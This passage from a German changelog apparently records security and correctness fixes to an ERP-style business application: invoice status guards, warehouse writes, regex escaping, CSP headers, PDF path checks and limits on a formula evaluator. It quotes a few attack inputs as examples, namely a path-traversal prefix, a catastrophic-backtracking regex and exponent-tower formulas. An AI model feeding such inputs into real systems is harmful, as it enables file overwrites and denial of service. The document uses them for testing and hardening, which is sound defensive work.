| Storno | **ja** | der Storno ist der *richtige* Weg, einen gebuchten Beleg zu korrigieren |
| Gutschrift | **ja**, aber nicht zusätzlich zum Storno | sonst zweimal erstattet |

Der DATEV-Export sperrt also den **Inhalt**, nicht den Zahlungsweg. Ein
pauschales „exportiert ⇒ nichts geht mehr" hätte genau die zwei Wege
blockiert, die eine falsche Rechnung heilen.

Dazu am Rande: `mark-vorkasse` prüft den Betrag jetzt (Zahl, nicht negativ),
lehnt eine zweite Vorkasse und eine Rechnung mit bereits erfassten Zahlungen
ab und setzt `paid` **nur, wenn die Vorauszahlung den Beleg deckt**. Der
Gesamtbetrag kommt wie in `payment-info` aus dem Modell; die Abweichung zu
`document_totals` ist Befund #17 und bleibt offen.

**Betroffene Dateien:** `backend/routes/invoices.py`,
`backend/tests/test_invoice_status_guards.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_invoice_status_guards.py` → **29 passed**.
Gegen den Stand **ohne** #13 scheitern 13 davon — die Lücken sind also real
und nicht bloß theoretisch. Die bestehenden Rechnungs-Suiten
(`vorkasse_schlussrechnung`, `final_invoice_modal`, `storno_invoice`,
`dunning_mahnwesen`, `skonto_payment`, `payment_method`, `invoice_refactor`)
liefern auf beiden Ständen **identisch 71 passed / 5 failed**; die fünf sind
vorbestehend (vier davon PDF-Rendering, lokal ohne passendes Pango).

**Oberfläche.** Ein Wächter, dessen Meldung niemand sieht, ist halb umgesetzt.
`OutgoingInvoicesTab` sperrt deshalb bei `paid` das Status-Auswahlfeld und
blendet „Bearbeiten" aus (bei `storniert` war beides schon vorher weg), und die
Fehlerzweige zeigen den Servertext als Toast statt ihn nur in die Konsole zu
schreiben. Drei davon riefen `window.alert` auf — in der Sandbox blockiert
(§7), die Meldung wäre also gar nicht angekommen.

**Folge fürs Aufräumen.** Belege in einem Endzustand lassen sich nicht mehr
über die API löschen — das ist der Kern des Fixes, aber es heißt auch, dass
Testläufe bezahlte und stornierte Rechnungen hinterlassen. Die neue Suite
räumt deshalb über die Datenbank auf, und zwar ausschließlich Dokumente mit
ihrer eigenen Laufmarke im Feld `notes`. Für alte Suiten bleibt der
Datenbank-Reset in den Einstellungen der Weg.

---

### Wareneingang schreibt positionsweise (Audit-Befund #14) – 2026-09-09

**Problem.** Beide Endpunkte des Wareneingangs lasen die Bestellung, änderten
*eine* Position in der gelesenen Kopie und schrieben mit
`{"$set": {"items": items_list}}` das **ganze Array** zurück. Daraus folgten
drei Fehler:

1. **Verlorene Erfassung.** Zwei Mitarbeiter erfassen gleichzeitig die
   Ist-Mengen zweier Positionen derselben Bestellung — der zweite Schreibvorgang
   überschreibt die Menge des ersten, ohne Meldung. Im Test mit sechs
   gleichzeitigen Erfassungen gingen **drei von sechs** verloren.
2. **Doppelversand an die Logistik.** `send-to-logistics` prüfte
   `sent_to_logistics` nicht. War schon eine Logistik-Position da, setzte der
   zweite Klick deren `quantity_production` **absolut** auf die Ist-Menge. Aus
   10.000 Stk., von denen 4.000 ins Lager abgespalten waren, wurden wieder
   10.000 — zusammen mit dem Lagerbestand also 14.000 im Umlauf. Das
   widerspricht direkt §5.5a.
3. **Kennzeichen vor dem Anlegen.** `sent_to_logistics` wurde gesetzt, *bevor*
   das Packing-Item existierte. Brach der Insert ab, galt die Position als
   erledigt, ohne dass die Ware irgendwo auftauchte.

**Fix.**

```python
# statt items_list[i]["received_quantity"] = qty + ganzes Array zurückschreiben
{"$set": {f"items.{idx}.received_quantity": received_qty}}
```

- `receive_items` schreibt nur noch das eine Feld und bildet `total_received`
  aus dem Rückgabewert von `find_one_and_update` — also aus einem Stand, den es
  wirklich gab.
- `send_to_logistics` lehnt eine bereits versendete Position ab (Meldung im
  `results`-Eintrag, wie die übrigen Fälle) und setzt das Kennzeichen **nach**
  dem Insert, wieder nur dieses eine Feld.
- Der Zweig „Logistik-Position existiert bereits" **überschreibt die Menge
  nicht mehr**, sondern meldet sie. Er ist nur noch für Altbestand ohne
  Kennzeichen erreichbar.

**Der Index ist ein Feldpfad.** `items.{idx}.received_quantity` entsteht aus
dem Rumpf der Anfrage. `_positionsindex` besteht deshalb auf einem echten
`int` im gültigen Bereich (`bool` ist in Python ein `int` — explizit
ausgeschlossen), `_menge` auf einer nicht-negativen Zahl. Vorher lief
`item_index < 0` bei einem String in einen `TypeError` und der Endpunkt
antwortete mit 500.

**Betroffene Dateien:** `backend/routes/warehouse.py`,
`backend/tests/test_warehouse_positional_writes.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_warehouse_positional_writes.py` →
**20 passed**. Gegen den Stand **ohne** #14 scheitern 13 davon, mit sprechenden
Zahlen:

| Fall | ohne #14 |
|---|---|
| 6 gleichzeitige Erfassungen | `{0: 10111, 1: None, 2: None, 3: 10444, 4: None, 5: 10666}` |
| erneut „an die Logistik" nach Abspaltung von 4.000 | `quantity_production` zurück auf 10.000 statt 6.000 |
| `item_index: "0"` | 500 statt einer Meldung |

Die Lager- und Muster-Suiten (`samples`, `sample_from_packing_item`,
`warehouse_incoming*`, `warehouse_palette_grouping`, `anonym_toggle`,
`packlist_laufzettel`, `split_off`, `lager_pick`) liefern auf beiden Ständen
**identisch 121 passed / 8 failed**; die acht sind vorbestehend und
datenabhängig (sie suchen Bestellungen und Lieferanten, die es auf einer
frischen Datenbank nicht gibt).

---

### Sammelbelege reservieren ihre Quellen (Audit-Befund #15) – 2026-09-09

**Problem.** `POST /sales-quotes/combine` und `POST /purchase-orders/combine`
liefen in dieser Reihenfolge: Quellen lesen und prüfen → Sammelbeleg
**einfügen** → Quellen per `update_many` auf `merged` setzen. Der Filter des
Updates trug weder den Status noch `merged_into` — beides stand nur in der
vorgelagerten Prüfung.

Zwischen Prüfung und Markierung liegt ein Fenster. Zwei Nutzer, die
überlappende Belege kombinieren, erzeugen dieselben Positionen in **zwei**
Sammelbelegen; beide verbrauchen eine Beleg- und Projektnummer, und die
gemeinsame Quelle zeigt am Ende nur auf einen davon. Fachlich: dieselbe Ware
zweimal angeboten bzw. zweimal bestellt. Scheiterte der letzte Schritt, stand
der Sammelbeleg schon in der Datenbank, während die Quellen weiter im Ablauf
waren.

**Fix.** Die Reihenfolge ist umgedreht — **erst reservieren, dann einfügen** —
und die Bedingung steht im Filter. Gemeinsame Logik in
`routes/helpers/merging.py`, weil beide Endpunkte sie brauchen und eine zweite
Spiegelung im Repo genau das ist, wovor CLAUDE.md §7 warnt.

```python
reserviert = await reserviere_quellen(
    db.sales_quotes, quotes, quote_number,
    {"status": {"$in": list(COMBINABLE_QUOTE_STATUS)}}, "quote_number", "Angebot")
try:
    await db.sales_quotes.insert_one(combined)
except Exception:
    await gib_quellen_frei(db.sales_quotes, reserviert, quote_number)
    raise
```

**Zwei Details, die leicht falsch werden:**

- **Der Rollback stellt den *ursprünglichen* Status wieder her**, nicht `draft`.
  Der Vorschlag im Audit setzte pauschal auf `draft` — ein versendetes Angebot
  wäre danach wieder ein Entwurf. `find_one_and_update` mit
  `ReturnDocument.BEFORE` liefert den Zustand vorher, daher kommt der Wert.
- **Freigegeben wird nur, was derselbe Aufruf reserviert hat**: der Filter des
  Rollbacks enthält `merged_into: <eigene Nummer>`.

Es gibt keine Transaktion (MongoDB ohne Replica Set, §2), deshalb Beleg für
Beleg mit Rücknahme bei Teilerfolg. Im Einkauf steht die Statusliste jetzt als
`NICHT_KOMBINIERBARE_BESTELLSTATUS` an einer Stelle und wird von Meldung und
Filter gemeinsam benutzt.

**Betroffene Dateien:** `backend/routes/helpers/merging.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/sales.py`,
`backend/routes/purchase.py`, `backend/tests/test_combine_reservation.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_combine_reservation.py` → **7 passed**,
fünf Läufe hintereinander stabil. Gegen den Stand **ohne** #15 scheitern die
beiden Gleichzeitigkeits-Tests in zwei von drei Läufen mit

```
genau ein Sammelangebot erwartet, Codes: [200, 200]
```

— also zwei Sammelbelege über dieselbe Quelle. Dass es nicht in *jedem* Lauf
auftritt, gehört zur Natur des Fehlers: serialisieren die beiden Aufrufe
zufällig, fängt ihn die alte Vorprüfung ab. Die Kombinier-Suiten
(`combine_orders_hardening`, `combine_purchase_orders`, `combine_sales_quotes`,
`prospect_conversion_combined_order`, `refactoring_iter119`, `permissions`)
liefern auf beiden Ständen **identisch 71 passed / 6 failed** (vorbestehend,
datenabhängig).

---

### Ein gescheiterter Mailversand ist ein Fehler (Audit-Befund #16) – 2026-09-09

**Problem.** `email_service.send_email` fängt jede Resend-Exception ab und gibt
`{"success": False, "error": ...}` zurück. Alle sechs Versand-Routen reichten
das unverändert mit **HTTP 200** weiter, und kein Aufrufer im Frontend prüfte
`res.data.success`. Fehlte der Key oder griff ein Rate-Limit, sah der Anwender
„Versendet", das Fenster schloss sich — und nichts war raus.

Bei der Rechnung ist das mehr als ein Anzeigefehler: der Kunde hat sie nie
bekommen, während Zahlungs- und Mahnfristen von einem Versand laufen, den es
nie gab.

**Fix.** Ein Wächter in `routes/helpers/mail_result.py`, aufgerufen **vor**
jeder Statusänderung am Beleg — ein Beleg gilt nur dann als versendet, wenn er
es auch ist. Die Statuswahl trennt zwei Ursachen, weil sie verschiedene Leute
betreffen:

| Status | Ursache | wer handelt |
|---|---|---|
| **503** | `RESEND_API_KEY` fehlt, der Dienst ist nicht eingerichtet | der Betreiber; ein zweiter Versuch hilft nicht |
| **502** | Versand unterwegs gescheitert (Rate-Limit, abgelehnte Adresse, Ausfall) | der Anwender; später kann es klappen |

Unterschieden wird über ein neues, maschinenlesbares Feld `reason` im Ergebnis
des Mailservice — nicht über den Text der Meldung. Der Servicetext geht
zusätzlich vollständig ins Log und **gekürzt auf 300 Zeichen** an den Aufrufer,
weil er in einer Fehlermeldung der Oberfläche landet.

Mitgenommen: die Abweichungs-Mail im Wareneingang meldete einen Ausfall bei
Resend als eigenen Fehler (500) und schrieb ihren Positionspfad aus einem
ungeprüften `item_index` — beides jetzt wie im Rest des Wareneingangs (§#14).

**Frontend.** Alle vier Aufrufer hatten bereits einen `catch` mit
Fehler-Toast — der Fix im Backend reicht also, damit die Meldung ankommt.
Ergänzt wurde nur die Einkaufsanfrage: schlagen dort *alle* Empfänger fehl,
nannte sie bisher keinen Grund, obwohl „Key fehlt" und „Adresse abgelehnt"
ganz verschiedene Reaktionen verlangen.

**Betroffene Dateien:** `backend/routes/helpers/mail_result.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/services/email_service.py`,
`backend/routes/sales.py`, `backend/routes/purchase.py`,
`backend/routes/invoices.py`, `backend/routes/warehouse.py`,
`frontend/src/components/purchase/inquiry/PurchaseInquiryEmailModal.js`,
`backend/tests/test_mail_versand_fehler.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_mail_versand_fehler.py` → **12 passed**.

Der Aufbau des Tests ist der Punkt, an dem hier am meisten schiefgehen kann:
**mit gültigem Key verschickt Resend echte Post** (§5.9). Geprüft wird deshalb
ohne Netz — die Wächterfunktion direkt, und **statisch**, dass jede Route, die
`send_email` aufruft, das Ergebnis auch prüft. Genau das war der Befund: die
Prüfung fehlte flächendeckend. Derselbe Sucher über beide Stände:

```
ALTER STAND (main): 6 Versandstellen ohne Ergebnisprüfung
    invoices.py:2280  purchase.py:2016  purchase.py:2705
    sales.py:1981     sales.py:2691     warehouse.py:791
NEUER STAND: 0
```

Die Endpunkte wirklich anzusprechen, verlangt einen Stand **ohne** Key — dort
steigt `send_email` in der ersten Zeile aus. Weil ein Test das dem Server nicht
ansehen kann, läuft dieser Teil nur mit ausdrücklicher Zusage
(`MAIL_TESTSTAND_OHNE_KEY=1`). Genommen wird dafür die **Abweichungs-Mail**:
sie ist die einzige Versand-Route ohne PDF-Anhang und damit die einzige, die
auf einem Rechner ohne passendes Pango überhaupt bis zum Mailversand kommt.
Die fünf Beleg-Versender sind end-to-end **nicht** geprüft — dieselbe Grenze
wie beim PDF-Rendering.

---

### Destruktive Endpunkte haengen an einem Recht (Audit-Befund #10) – 2026-09-09

**Problem.** Der Befund listete 14 Endpunkte, die nur „angemeldet" verlangten:
Löschen von Angebot, AB, Lagerbestand, Lieferschein und Eingangsrechnung samt
Datei, Stornieren, Gutschreiben, DATEV-Export.

**Der größte Teil war mit #3 bereits erledigt.** Der Wachdienst hängt am Router
und leitet die Methode auf ein Recht ab (`DELETE → can_delete_*`, `POST` auf
eine Ressource → `can_edit_*`). Deshalb steht hier auch kein wiederholter
Code, sondern ein **Test**, der für jeden Endpunkt der Befundtabelle prüft,
dass die Ableitung das erwartete Recht ergibt — und dass `DELETE` nie auf
`view` fällt.

**Übrig blieb genau eine Lücke, die keine Ableitung findet: ein GET, das
schreibt.** `GET /datev/buchungsstapel` setzt `datev_exported_at` und
entscheidet damit, welche Belege je wieder in einem Stapel landen (§5.7). Unter
`can_view_accounting` hätte das jeder Lesende gekonnt — ein Klick auf
„Herunterladen" nimmt Belege dauerhaft aus dem nächsten Export.

```python
current_user: User = Depends(require_permission("can_edit_accounting")),
```

**Der Test sucht die Gattung, nicht den Einzelfall.** Er geht alle GET-Routen
durch und meldet jede, deren Handler schreibende Mongo-Aufrufe enthält. Sechs
sind eingeordnet und begründet (PDF-Kennzeichen, idempotente Vorbelegung von
Einstellungen, Nachziehen von Altbestand), der siebte ist der DATEV-Stapel mit
eigenem Recht. Eine neue schreibende GET-Route fällt damit auf, statt still
unter `can_view_*` zu laufen.

**Betroffene Dateien:** `backend/routes/datev.py`,
`backend/tests/test_destruktive_endpunkte.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_destruktive_endpunkte.py` → **18 passed**.
Gegenprobe der Flag-Erkennung: `/api/datev/buchungsstapel` liefert
`{'can_edit_accounting'}`, `/api/datev/preview` und `/api/datev/debitoren`
liefern nichts — der Sucher unterscheidet also wirklich.

---

### Der letzte Admin laesst sich nicht entfernen (Audit-Befund #22) – 2026-09-09

**Problem.** `delete_user` schützte nur das eigene Konto, `update_user` gar
nichts. Ein Admin konnte sich selbst auf `employee` setzen, sich deaktivieren
oder den einzigen anderen Admin löschen.

Was danach passiert, ist der eigentliche Punkt: **es gibt keinen Weg zurück
über die Oberfläche.** `create_admin.py` legt nur an, solange *kein* Admin
existiert, und `POST /auth/register` verlangt seit #1 selbst einen
Admin-Token. Übrig bliebe der Direktzugriff auf die Datenbank — auf dem Server
also Shell-Zugang zum Mongo-Container.

**Fix.** `assert_nicht_letzter_admin(db, user_id, was)` in `routes/auth.py`,
aufgerufen beim Herabstufen, beim Deaktivieren und beim Löschen.

> **Gezählt werden nur *aktive* Admins.** Ein deaktivierter Zugang kommt seit
> #23 nicht mehr durch den Login und ist damit kein Rückweg — ihn mitzuzählen
> hieße, sich auf eine Tür zu verlassen, die zugemauert ist.

**Wo der Wächter im Alltag nicht anschlägt.** Beim Löschen ist er über die API
nicht erreichbar: wer löschen darf, ist selbst Admin, und das eigene Konto ist
ohnehin gesperrt — es gibt also immer einen zweiten aktiven Admin. Erreichbar
wird er erst, wenn ein bereits deaktivierter Admin mit einem noch gültigen
Token löscht (Tokens überleben das Deaktivieren, §5.8, offener Teil von #3).
Er steht trotzdem dort, und der Test prüft ihn direkt statt über den Endpunkt.

**Zweiter Teil: das eigene Profil.** Die Profilseite schickte Vor- und
Nachnamen per `PUT /users/{id}` — Admin-only, für jeden Mitarbeiter also ein
403 bei jedem Speichern. Dafür gibt es jetzt `PATCH /users/me` mit einer
Feldliste aus genau zwei Einträgen. Rolle, Rechte, `is_active` und die E-Mail
bleiben bewusst außen vor: das sind Entscheidungen der Verwaltung, nicht des
Nutzers. Ein Test schickt sie trotzdem mit und prüft, dass sie nicht ankommen.

**Betroffene Dateien:** `backend/routes/auth.py`,
`frontend/src/components/settings/ProfilePage.js`,
`backend/tests/test_letzter_admin.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_letzter_admin.py` → **12 passed**, drei
Läufe hintereinander stabil und ohne Rückstände (das Testkonto steht danach
wieder auf `admin`). Gegen den Stand **ohne** #22 scheitern 5 davon, 2 weitere
laufen in einen Folgefehler — dort gelingt die Selbst-Herabstufung, und der
Test verliert seinen eigenen Zugang. Genau das ist der Befund.
`npx craco build` meldet „Compiled successfully".

---

### Security-Header am Reverse Proxy (Audit-Befund #25) – 2026-09-09

**Problem.** Gesetzt waren `X-Content-Type-Options`, `X-Frame-Options` und
`Referrer-Policy`. Es fehlten **HSTS**, eine **CSP** und die
`Permissions-Policy`; außerdem verriet Caddy sich selbst im `Server`-Header.

Eine CSP war vorher schlicht nicht möglich: `index.html` trug ein
Inline-Skript — den Emergent-Badge-Remover, der zudem per `setInterval` jede
Sekunde weiterlief — und die Schriften kamen von Google. Beides ist weg (die
Schriften mit #19, der Remover samt dem dazugehörigen CSS-Block hier), und
damit trägt `script-src 'self'`.

**Fix.** In `deploy/Caddyfile`:

```
Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=(), usb=()"
-Server
Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self'; connect-src 'self'; frame-src 'self' blob:; form-action 'self'; base-uri 'self'; frame-ancestors 'self'; object-src 'none'"

@ueber_tls expression {http.request.scheme} == "https"
header @ueber_tls Strict-Transport-Security "max-age=31536000; includeSubDomains"
```

**HSTS hängt an einem Matcher.** Bei `SITE_ADDRESS=:80` läuft der Stack als
reines HTTP; ein HSTS-Header ist dort entweder wirkungslos oder — hinter einem
fremden TLS-Terminator auf derselben Domain — schädlich für Nachbar-Hosts.

> **Beinahe eine Falle eingebaut.** Der erste Entwurf machte die CSP über
> `{$CONTENT_SECURITY_POLICY:vorgabe}` aus `server.env` überschreibbar. `caddy
> adapt` zeigt: bei einer leer **gesetzten** Variablen fällt Caddy *nicht* auf
> die Vorgabe zurück, sondern erzeugt `"Content-Security-Policy": [""]` — und
> ein leerer CSP-Header schaltet die Politik ab. Das leere Feld in
> `server.env.example` hätte sie also still ausgehebelt. Die Politik steht
> deshalb fest im Caddyfile; gelockert wird dort gezielt und mit
> `restart caddy`.

**Betroffene Dateien:** `deploy/Caddyfile`,
`frontend/public/index.html`, `backend/tests/test_security_header.py` (neu),
`AUDIT.md`.

**Verifikation.** Drei Ebenen, weil eine falsche CSP die App beim Kunden
lahmlegt:

1. `caddy validate` im echten `caddy:2-alpine`-Image, für
   `SITE_ADDRESS=:80` **und** für eine Domain: *Valid configuration*. Der erste
   Versuch mit `expression {http.request.tls}` fiel hier durch (CEL verlangt
   `bool`) — ohne diesen Lauf wäre ein nicht startfähiger Proxy ins Repo
   gegangen.
2. **Die CSP gegen das echte Bundle**: ein kleiner Server liefert den fertigen
   Build mit exakt den Headern aus dem Caddyfile aus und reicht `/api` an einen
   Teststand durch. Angemeldet, Dashboard, Verkauf, Buchhaltung, Einstellungen
   und Logistik durchgeklickt — **alle 15 API-Aufrufe, das Bundle, das CSS und
   die lokale Inter-Schrift kommen mit 200 durch, keine einzige Verletzung aus
   der Anwendung.** Ein absichtlich eingeschleustes Inline-Skript wird
   dagegen blockiert (`script-src-elem <- inline`) — die Politik ist also
   scharf und tut genau das, wofür sie da ist.
3. `pytest tests/test_security_header.py` → **16 passed**, darunter der
   Wächter „kein Inline-Skript in `index.html`": kommt je wieder eines hinein,
   fällt es hier auf und nicht erst beim Kunden im Browser.

---

### Suchbegriffe sind Text, kein Regex (Audit-Befund #27) – 2026-09-09

**Problem.** Drei Suchendpunkte reichten `q` unverändert in ein
`{"$regex": q}`: `purchase-orders/search/by-number`, `project/search` (fünf
Felder über drei Sammlungen) und `production-plan/search` (fünf Felder je
Bestellung). Damit war jeder Suchbegriff Programmcode.

Zwei Folgen — die unauffällige ist die häufigere:

- **Falsche Treffer im Alltag.** Wer `2.5` sucht, meint `2.5`; im Regex steht
  der Punkt für *irgendein* Zeichen und findet auch `215`.
- **Langsame Scans.** `(a+)+$` lässt die Auswertung katastrophal
  zurückfallen. Der Server hat **einen** uvicorn-Worker (§5.8) — eine solche
  Anfrage blockiert alle anderen Nutzer mit.
- Ein syntaktisch kaputter Begriff wie `[` war schlicht ein **500**.

Dazu das Nummernkreis-Präfix: es kommt aus den Geschäftsregeln und landete roh
in `_max_suffix`. Ein Präfix wie `.*` fände dort *jeden* Beleg und setzte den
Zähler bei der Erstbefüllung auf dessen höchste Nummer.

**Fix.** `routes/helpers/suche.py` mit `suchmuster()` und `praefix_muster()`;
sechs Fundstellen umgestellt, dazu ein Längenlimit von 100 Zeichen — auch ein
*escapter* Regex über fünf Felder kostet, wenn er 50 kB lang ist.

**Zwei Fehler beim Umbau, beide erst beim Ausführen sichtbar:** in
`logistics_service.py` war `re` nicht importiert (NameError beim ersten
erzeugten Lieferschein), in `settings.py` fehlte der Import von `suchmuster`
(500 bei jeder Produktionsplan-Suche). Beides fällt statisch nicht auf.
Deshalb gehören zum Test jetzt **beide** Ebenen: ein Prüfer, dass jede Datei,
die `re.` benutzt, es auch importiert — und Aufrufe der drei Suchendpunkte
gegen die laufende API.

**Betroffene Dateien:** `backend/routes/helpers/suche.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/helpers/numbering.py`,
`backend/routes/purchase.py`, `backend/routes/sales.py`,
`backend/routes/settings.py`, `backend/services/logistics_service.py`,
`backend/tests/test_suchmuster.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_suchmuster.py` → **38 passed**. Gegen den
Stand **ohne** #27 scheitern 5 davon; der sprechendste Vergleich:

| `GET /api/project/search?q=[` | |
|---|---|
| alter Stand | **HTTP 500** |
| neuer Stand | HTTP 200 |

Ein Sucher über `routes/` und `services/` prüft zusätzlich, dass **kein**
`$regex` mehr einen ungeprüften Wert bekommt — genau er hat beim Umbau die
übersehene Stelle in `logistics_service.py` gefunden.

---

### Dateinamen aus Belegnummern (Audit-Befund #28) – 2026-09-09

**Problem.** Der Dateiname eines erzeugten PDFs entsteht aus der Belegnummer
(`quote_{quote_number}.pdf`) und die aus dem Nummernkreis-Präfix der
Geschäftsregeln. Bis 2026-09-09 durfte das **jeder angemeldete Mitarbeiter**
setzen (#11), und ein Präfix wie `../../app/routes/x` schrieb das PDF damit
außerhalb des Zielordners — unter `/app` gehört alles `appuser`, der Prozess
darf dort also schreiben. Codeausführung folgt daraus nicht (uvicorn lädt ohne
Reload keine neuen Dateien), wohl aber das Überschreiben fremder Dateien.

**Fix.** Die Prüfung beim Speichern kam mit #11. Hier steht die **zweite**
Sperre in `services/pdf_security.py`, für Altbestand und für jeden künftigen
Aufrufer mit einem Namen aus anderer Quelle:

```python
def sicherer_ausgabepfad(output_dir, filename) -> Path:
    ordner = Path(output_dir).resolve()
    ziel = (ordner / sicherer_dateiname(filename)).resolve()
    if ziel.parent != ordner:
        raise ValueError(...)
```

Zwei Stufen mit Absicht: der Name wird bereinigt (alles außer `A-Za-z0-9._-`
wird `_`, führende Punkte fallen weg — `..` wäre sonst der Weg nach oben, und
ein führender Punkt macht die Datei unter Linux unsichtbar), und **danach**
wird das Ergebnis aufgelöst und gegen den Zielordner gehalten. Die erste Stufe
allein lässt sich überlisten, die zweite allein ist schwer zu lesen.

**Betroffene Dateien:** `backend/services/pdf_security.py`,
`backend/services/pdf_service.py`, `backend/tests/test_pdf_dateiname.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_pdf_dateiname.py` → **17 passed**,
darunter genau das Beispiel aus dem Befund. Ein Test prüft zusätzlich, dass
`generate_pdf` den Helfer auch wirklich benutzt und nicht mehr
`Path(output_dir) / filename` — eine Sperre, an der man vorbeigeht, ist keine.

---

### Der Formel-Evaluator hat Grenzen (Audit-Befund #29) – 2026-09-09

**Problem.** Die Gewichtsformel steht in den Geschäftsregeln und ist damit
Eingabe. Die AST-Whitelist war schon richtig — keine Namen, keine Aufrufe,
keine Attribute —, aber sie kannte keine Grenze für die **Größe** des
Ergebnisses:

- `breite**9**9**9` beschäftigt den Prozess praktisch endlos. Der Server hat
  **einen** uvicorn-Worker (§5.8) — eine einzige Gewichtsberechnung legt damit
  alle Nutzer still.
- `10.0**400` wirft `OverflowError`. Der war nicht gefangen und kam als **500
  aus jeder Gewichtsberechnung**, nicht nur aus der einen.

**Fix.** `MAX_EXPONENT = 16` (Quadrat und Kubik bleiben, alles darüber ist kein
Rechenweg mehr), `MAX_FORMEL_LAENGE = 200`, und der `except`-Zweig fängt jetzt
auch `OverflowError`, `RecursionError`, `MemoryError` und `TypeError`.

**Dazu die Prüfung beim Speichern.** Die Formel wird bei *jeder* Angebots- und
Anfrageposition ausgewertet; einmal beim Speichern probezurechnen ist der
billigste Ort, sie zu prüfen. Dafür ist `_parse_formula` in zwei Teile
zerlegt:

| Funktion | Verhalten | wo |
|---|---|---|
| `formel_ausdruck` | setzt die Werte ein | gemeinsam |
| `pruefe_formel` | **wirft** bei einem Fehler | beim Speichern |
| `_parse_formula` | schluckt und liefert `None` | bei jeder Position |

Das Schlucken ist im Alltag richtig — eine kaputte Formel soll die
Angebotsanlage nicht abbrechen, sondern nur kein Gewicht liefern. Beim
Speichern ist es genau falsch herum: dort will man den Fehler sehen. Ohne die
Trennung hätte die Prüfung nichts gemerkt (erster Anlauf: `_pruefe_gewichtsformeln`
rief `_parse_formula` und ließ jede kaputte Formel durch).

**Betroffene Dateien:** `backend/utils/weight.py`, `backend/routes/settings.py`,
`backend/tests/test_gewichtsformel_grenzen.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_gewichtsformel_grenzen.py` → **19 passed**.
Der Potenzturm bricht jetzt in unter 0,5 s ab statt zu hängen; `10.0**400`
liefert `None` statt eines 500. Die bestehenden Gewichts- und
Einstellungs-Suiten (`article_weight_assignment`, `freight_weight_calculation`,
`freight_weight_fix`, `settings_guard`) laufen unverändert: 53 passed.

---

### Ordner sind privat, auch beim Zuordnen (Audit-Befund #30) – 2026-09-09

**Problem.** Ordner gehören ihrem Ersteller, sofern nicht `is_public`. Listen,
Umbenennen und Löschen hielten sich daran. Die **Zuordnung** eines Belegs tat
es nicht: `folder_id` lief als gewöhnliches Feld durch den PUT und wurde
ungeprüft geschrieben. Wer eine fremde Ordner-ID kennt oder rät, legt seinen
Beleg damit in einen Ordner, den er selbst nicht sieht — der Beleg verschwindet
für ihn aus der Übersicht und taucht beim Besitzer unerwartet auf.

Dazu die andere Richtung: **Admins konnten fremde Ordner nicht verwalten.**
Verlässt ein Mitarbeiter die Firma, blieben seine privaten Ordner samt den
Belegen darin liegen, und niemand kam mehr heran.

**Fix.** `routes/helpers/folders.py` mit `assert_ordner_zuweisbar` (an sechs
Zuordnungsstellen: Verkaufsanfrage zweimal, Angebot, AB, Einkaufsanfrage,
Bestellung) und `assert_ordner_verwaltbar`, das die zehn wiederholten
Besitzerprüfungen ersetzt und den Admin-Fall ergänzt.

> **404, nicht 403.** Für diesen Nutzer gibt es den Ordner nicht; ein 403 würde
> bestätigen, dass die ID existiert. `folder_id: None` — „aus dem Ordner
> nehmen" — bleibt immer erlaubt.

**Betroffene Dateien:** `backend/routes/helpers/folders.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/sales.py`,
`backend/routes/purchase.py`, `backend/tests/test_ordner_zuordnung.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_ordner_zuordnung.py` → **7 passed** (der
Test braucht zwei Nutzer und legt sich dafür einen Kollegen an). Gegen den
Stand **ohne** #30 scheitern 3 davon: der fremde Privatordner wird
angenommen, eine erfundene ID auch, und der Admin kommt an den Ordner des
Kollegen nicht heran. Die Verkaufs-Suiten (`quote_status_guards`,
`combine_reservation`, `update_whitelist`) laufen unverändert: 61 passed.

---

### Skonto gehört zur Zahlung, nicht zur Rechnung (Audit-Befund #31) – 2026-09-09

**Problem.** `confirm-payment` berechnete den Skonto als `brutto * satz` — also
auf den **vollen** Rechnungsbetrag — und das **je Zahlung**. Danach summierte

```python
total_paid = sum(amount + credit_amount) + sum(skonto_amount wenn angewandt)
```

alles auf. Zwei Teilzahlungen mit Skonto zählten den Skonto damit doppelt: die
Rechnung galt als getilgt oder überzahlt, obwohl Geld fehlte — und im
Mahnwesen taucht sie danach nie wieder auf.

**Fix.** Die Sicht der einzelnen Zahlung: wer 2 % Skonto zieht, überweist 98 %
der Forderung. Die Zahlung tilgt also `betrag / (1 - satz)`, und die Differenz
ist der gewährte Skonto — gedeckelt auf das, was noch offen ist, damit
Rundungen die Rechnung nicht überzahlen.

Für eine **volle** Zahlung ändert sich dadurch nichts: dort ist
`betrag = brutto × (1 − satz)`, und `betrag / (1 − satz)` ergibt wieder genau
`brutto`. Nur Teilzahlungen rechnen anders — und richtig.

**Betroffene Dateien:** `backend/routes/invoices.py`,
`backend/tests/test_skonto_teilzahlung.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_skonto_teilzahlung.py` → **5 passed**,
gegen den Stand **ohne** #31 scheitern 3 davon. Der Vergleich in Zahlen, zwei
Teilzahlungen von 300 € auf eine Rechnung über 1.190 € brutto mit 2 % Skonto:

| | getilgt |
|---|---|
| alter Stand | **647,60 €** (600 € Bargeld + **zweimal** 23,80 € Rechnungsskonto) |
| neuer Stand | 612,24 € (600 € + der Skonto, der zu 600 € gehört) |

Ein einzelner Test hatte anfangs eine falsche Annahme: zwei Zahlungen über je
49 % des Bruttobetrags tilgen mit 2 % Skonto die Rechnung **wirklich** — der
Test hätte also einen richtigen Wert angemahnt. Er prüft jetzt die Eigenschaft
selbst statt einen Grenzwert. Die bestehenden Suiten `skonto_payment` und
`dunning_mahnwesen` liefern auf beiden Ständen identisch 30 passed / 2 failed
(vorbestehend).

---

### Der Zähler-Index ist eine Startbedingung (Audit-Befund #40) – 2026-09-09

